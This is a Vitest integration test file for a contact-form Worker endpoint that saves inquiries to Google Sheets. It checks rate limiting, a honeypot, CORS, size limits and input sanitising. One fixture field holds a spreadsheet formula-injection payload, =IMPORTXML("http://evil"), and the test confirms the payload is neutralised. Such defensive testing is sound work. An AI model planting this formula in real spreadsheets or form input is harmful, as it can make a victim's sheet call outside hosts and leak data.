import { beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { handleContactRequest } from '../../../functions/api/contactos';
import { clearGoogleTokenCache } from '../../../functions/lib/googleSheets';
import type { RateLimitStore, WorkerEnv } from '../../../functions/lib/types';

function createMemoryKv(): RateLimitStore & { store: Map<string, string> } {
  const store = new Map<string, string>();
  return {
    store,
    async get(key: string) {
      return store.get(key) ?? null;
    },
    async put(key: string, value: string) {
      store.set(key, value);
    },
  };
}

async function generateTestPrivateKeyPem(): Promise<string> {
  const keyPair = await crypto.subtle.generateKey(
    {
      name: 'RSASSA-PKCS1-v1_5',
      modulusLength: 2048,
      publicExponent: new Uint8Array([1, 0, 1]),
      hash: 'SHA-256',
    },
    true,
    ['sign', 'verify'],
  );

  const pkcs8 = await crypto.subtle.exportKey('pkcs8', keyPair.privateKey);
  const base64 = Buffer.from(pkcs8).toString('base64');
  const lines = base64.match(/.{1,64}/g)?.join('\n') ?? base64;
  return `-----BEGIN PRIVATE KEY-----\n${lines}\n-----END PRIVATE KEY-----`;
}

function makePostRequest(
  body: unknown,
  headers: Record<string, string> = {},
): Request {
  return new Request('https://garu.test/api/contactos', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Origin: 'https://garudesarrollos.com.ar',
      'CF-Connecting-IP': '190.12.34.56',
      ...headers,
    },
    body: typeof body === 'string' ? body : JSON.stringify(body),
  });
}

const VALID_BODY = {
  nombre: '  María Gómez  ',
  telefono: '+54 9 2622 555-123',
  localidad: 'Tupungato',
  email: '',
  consulta: '=IMPORTXML("http://evil") consulta de prueba en Tupungato',
  consentimiento: true,
  versionAviso: 'v1.0-2026',
  _hp: '',
};

let testPrivateKeyPem = '';

beforeAll(async () => {
  testPrivateKeyPem = await generateTestPrivateKeyPem();
});

beforeEach(() => {
  clearGoogleTokenCache();
});

function createEnv(kv: RateLimitStore): WorkerEnv {
  return {
    GOOGLE_SHEET_ID: 'sheet-test-123',
    GOOGLE_SERVICE_ACCOUNT_EMAIL: 'garu-bot@test.iam.gserviceaccount.com',
    GOOGLE_PRIVATE_KEY: testPrivateKeyPem,
    GOOGLE_SHEET_TAB: 'Consultas',
    ALLOWED_ORIGIN: 'https://garudesarrollos.com.ar',
    RATE_LIMIT_KV: kv,
  };
}

describe('POST /api/contactos (integración Worker)', () => {
  it('escribe exactamente una fila sanitizada en Consultas!A:I con RAW, versionAviso y estado Pendiente, devolviendo 201', async () => {
    const kv = createMemoryKv();
    const fetchMock = vi.fn<typeof fetch>(async (input) => {
      const url = String(input);
      if (url.includes('oauth2.googleapis.com/token')) {
        return new Response(
          JSON.stringify({ access_token: 'mock-access-token', expires_in: 3600 }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      return new Response(JSON.stringify({ updates: { updatedRows: 1 } }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      });
    });

    const fixedNow = Date.UTC(2026, 11, 14, 7, 15, 0);
    const response = await handleContactRequest(
      makePostRequest(VALID_BODY),
      createEnv(kv),
      { fetchImpl: fetchMock, nowMs: fixedNow },
    );

    expect(response.status).toBe(201);
    const json = (await response.json()) as { ok: boolean; idConsulta: string };
    expect(json.ok).toBe(true);
    expect(json.idConsulta).toMatch(/^GARU-20261214-[0-9A-F]{6}$/);

    // Verifica que la IP no se guardó en claro en KV
    for (const key of kv.store.keys()) {
      expect(key).not.toContain('190.12.34.56');
      expect(key).toMatch(/^rl:[0-9a-f]{64}$/);
    }

    // Verifica llamada exacta a Google Sheets API v4
    const sheetsCall = fetchMock.mock.calls.find((call) =>
      String(call[0]).includes('sheets.googleapis.com'),
    );
    expect(sheetsCall).toBeDefined();
    expect(String(sheetsCall?.[0])).toContain('valueInputOption=RAW');
    expect(String(sheetsCall?.[0])).toContain('Consultas!A%3AI');

    const sheetsPayload = JSON.parse(String(sheetsCall?.[1]?.body)) as {
      values: string[][];
    };
    const row = sheetsPayload.values[0];
    expect(row).toEqual([
      json.idConsulta,
      '2026-12-14T07:15:00.000Z',
      'María Gómez',
      '\'+54 9 2622 555-123',
      'Tupungato',
      '',
      '\'=IMPORTXML("http://evil") consulta de prueba en Tupungato',
      'SI (v1.0-2026)',
      'Pendiente',
    ]);
  });

  it('descarta silenciosamente el honeypot (_hp lleno) devolviendo 200 con 0 llamadas a Google Sheets (RF-9.3)', async () => {
    const kv = createMemoryKv();
    const fetchMock = vi.fn<typeof fetch>();

    const response = await handleContactRequest(
      makePostRequest({ ...VALID_BODY, _hp: 'spam-bot' }),
      createEnv(kv),
      { fetchImpl: fetchMock },
    );

    expect(response.status).toBe(200);
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('aplica rate-limit de 5 envíos / 10 minutos y rechaza el 6.º con 429 + Retry-After (RF-9.3)', async () => {
    const kv = createMemoryKv();
    const fetchMock = vi.fn<typeof fetch>(async (input) => {
      const url = String(input);
      if (url.includes('oauth2.googleapis.com/token')) {
        return new Response(
          JSON.stringify({ access_token: 'mock-token', expires_in: 3600 }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      return new Response(JSON.stringify({ updates: { updatedRows: 1 } }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      });
    });

    const baseNow = Date.UTC(2026, 11, 14, 8, 0, 0);
    const env = createEnv(kv);

    for (let i = 0; i < 5; i += 1) {
      const res = await handleContactRequest(makePostRequest(VALID_BODY), env, {
        fetchImpl: fetchMock,
        nowMs: baseNow + i * 1000,
      });
      expect(res.status).toBe(201);
    }

    const callsBeforeSixth = fetchMock.mock.calls.length;
    const sixth = await handleContactRequest(makePostRequest(VALID_BODY), env, {
      fetchImpl: fetchMock,
      nowMs: baseNow + 10_000,
    });

    expect(sixth.status).toBe(429);
    expect(Number(sixth.headers.get('Retry-After'))).toBeGreaterThan(0);
    expect(fetchMock.mock.calls.length).toBe(callsBeforeSixth);
  });

  it('devuelve 400 con fieldErrors en payload inválido y 0 escrituras en Sheets', async () => {
    const kv = createMemoryKv();
    const fetchMock = vi.fn<typeof fetch>();

    const response = await handleContactRequest(
      makePostRequest({
        nombre: 'A',
        telefono: '123',
        consulta: 'corto',
        consentimiento: false,
        versionAviso: '',
      }),
      createEnv(kv),
      { fetchImpl: fetchMock },
    );

    expect(response.status).toBe(400);
    const json = (await response.json()) as {
      ok: boolean;
      code: string;
      fieldErrors: Record<string, string>;
    };
    expect(json.ok).toBe(false);
    expect(json.code).toBe('VALIDATION_ERROR');
    expect(json.fieldErrors.nombre).toBeDefined();
    expect(json.fieldErrors.consentimiento).toBeDefined();
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it.each([undefined, '', '  ', null, 123])('rechaza localidad faltante o inválida (%j) sin escribir en Sheets', async (localidad) => {
    const fetchMock = vi.fn<typeof fetch>();
    const response = await handleContactRequest(
      makePostRequest({ ...VALID_BODY, localidad }),
      createEnv(createMemoryKv()),
      { fetchImpl: fetchMock },
    );
    expect(response.status).toBe(400);
    const data = await response.json() as { fieldErrors: Record<string, string> };
    expect(data.fieldErrors.localidad).toBeDefined();
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('rechaza orígenes CORS no autorizados con 403 y responde 204 a OPTIONS válido', async () => {
    const kv = createMemoryKv();
    const env = createEnv(kv);

    const forbidden = await handleContactRequest(
      makePostRequest(VALID_BODY, { Origin: 'https://atacante.example' }),
      env,
    );
    expect(forbidden.status).toBe(403);

    const preflight = await handleContactRequest(
      new Request('https://garu.test/api/contactos', {
        method: 'OPTIONS',
        headers: { Origin: 'https://garudesarrollos.com.ar' },
      }),
      env,
    );
    expect(preflight.status).toBe(204);
    expect(preflight.headers.get('Access-Control-Allow-Origin')).toBe(
      'https://garudesarrollos.com.ar',
    );
  });

  it('devuelve 502 si falla Google Sheets y 504 ante timeout (nunca 2xx sin confirmación)', async () => {
    const kv = createMemoryKv();

    const failingFetch = vi.fn<typeof fetch>(async (input) => {
      if (String(input).includes('oauth2.googleapis.com/token')) {
        return new Response(
          JSON.stringify({ access_token: 'mock-token', expires_in: 3600 }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      return new Response('Service Unavailable', { status: 503 });
    });

    const errRes = await handleContactRequest(
      makePostRequest(VALID_BODY),
      createEnv(kv),
      { fetchImpl: failingFetch },
    );
    expect(errRes.status).toBe(502);

    const timeoutFetch = vi.fn<typeof fetch>(async () => {
      const abortErr = new Error('Timed out');
      abortErr.name = 'AbortError';
      throw abortErr;
    });

    const timeoutRes = await handleContactRequest(
      makePostRequest(VALID_BODY, { 'CF-Connecting-IP': '190.12.34.99' }),
      createEnv(kv),
      { fetchImpl: timeoutFetch },
    );
    expect(timeoutRes.status).toBe(504);
  });

  it('rechaza payloads mayores a 8 KB con 400 INVALID_REQUEST', async () => {
    const kv = createMemoryKv();
    const hugeBody = JSON.stringify({
      ...VALID_BODY,
      consulta: 'x'.repeat(9000),
    });

    const res = await handleContactRequest(
      makePostRequest(hugeBody),
      createEnv(kv),
    );
    expect(res.status).toBe(400);
  });

  it('permite el origen del propio endpoint y rechaza terceros sin lista CORS', async () => {
    const env = {...createEnv(createMemoryKv()), ALLOWED_ORIGIN: undefined};
    const fetchMock = vi.fn<typeof fetch>();
    const same = await handleContactRequest(makePostRequest({...VALID_BODY, _hp: 'bot'}, {Origin: 'https://garu.test'}), env, {fetchImpl: fetchMock});
    expect(same.status).toBe(200);
    expect(same.headers.get('Access-Control-Allow-Origin')).toBe('https://garu.test');
    for (const origin of ['https://atacante.example', 'null', '']) {
      const other = await handleContactRequest(makePostRequest(VALID_BODY, {Origin: origin}), env, {fetchImpl: fetchMock});
      expect(other.status).toBe(403);
      expect(other.headers.get('Access-Control-Allow-Origin')).toBeNull();
    }
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('conserva el acceso sin Origin, sin relajar el limite de frecuencia', async () => {
    const fetchMock = vi.fn<typeof fetch>();
    const request = new Request('https://garu.test/api/contactos', {
      method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({...VALID_BODY, _hp: 'bot'}),
    });
    const response = await handleContactRequest(request, createEnv(createMemoryKv()), {fetchImpl: fetchMock});
    expect(response.status).toBe(200);
    expect(response.headers.get('Access-Control-Allow-Origin')).toBeNull();
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('cancela el stream cuando excede el limite real sin Content-Length', async () => {
    const cancel = vi.fn();
    const stream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(new Uint8Array(4096));
        controller.enqueue(new Uint8Array(4097));
      },
      cancel,
    });
    const init: RequestInit & {duplex: 'half'} = {
      method: 'POST', headers: {'Content-Type': 'application/json'}, body: stream, duplex: 'half',
    };
    const fetchMock = vi.fn<typeof fetch>();
    const res = await handleContactRequest(new Request('https://garu.test/api/contactos', init), createEnv(createMemoryKv()), {fetchImpl: fetchMock});
    expect(res.status).toBe(400);
    expect(await res.json()).toMatchObject({code: 'INVALID_REQUEST'});
    expect(cancel).toHaveBeenCalled();
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('devuelve 503 sin revelar detalles ni acceder a Sheets si falta KV o falla', async () => {
    const fetchMock = vi.fn<typeof fetch>();
    const missing = {...createEnv(createMemoryKv()), RATE_LIMIT_KV: undefined};
    const readFail = createEnv({async get() {throw new Error('detalle sensible');}, async put() {}});
    const writeFail = createEnv({async get() {return null;}, async put() {throw new Error('detalle sensible');}});
    for (const env of [missing, readFail, writeFail]) {
      const res = await handleContactRequest(makePostRequest(VALID_BODY), env, {fetchImpl: fetchMock});
      expect(res.status).toBe(503);
      const body = await res.text();
      expect(JSON.parse(body)).toMatchObject({ok: false, code: 'INTERNAL_ERROR'});
      expect(body).not.toContain('detalle sensible');
    }
    expect(fetchMock).not.toHaveBeenCalled();
  });

  it('mantiene el fallback de desarrollo para loopback sin KV', async () => {
    const fetchMock = vi.fn<typeof fetch>(async () => {
      return new Response(JSON.stringify({access_token: 'mock-access-token', expires_in: 3600, updates: {updatedRows: 1}}), {status: 200});
    });
    const env = {...createEnv(createMemoryKv()), RATE_LIMIT_KV: undefined};
    const request = new Request('http://localhost:8788/api/contactos', {
      method: 'POST', headers: {'Content-Type': 'application/json', Origin: 'http://localhost:8788', 'CF-Connecting-IP': '127.0.0.1'},
      body: JSON.stringify(VALID_BODY),
    });
    const response = await handleContactRequest(request, env, {fetchImpl: fetchMock});
    expect(response.status).toBe(201);
    expect(fetchMock).toHaveBeenCalled();
  });
});
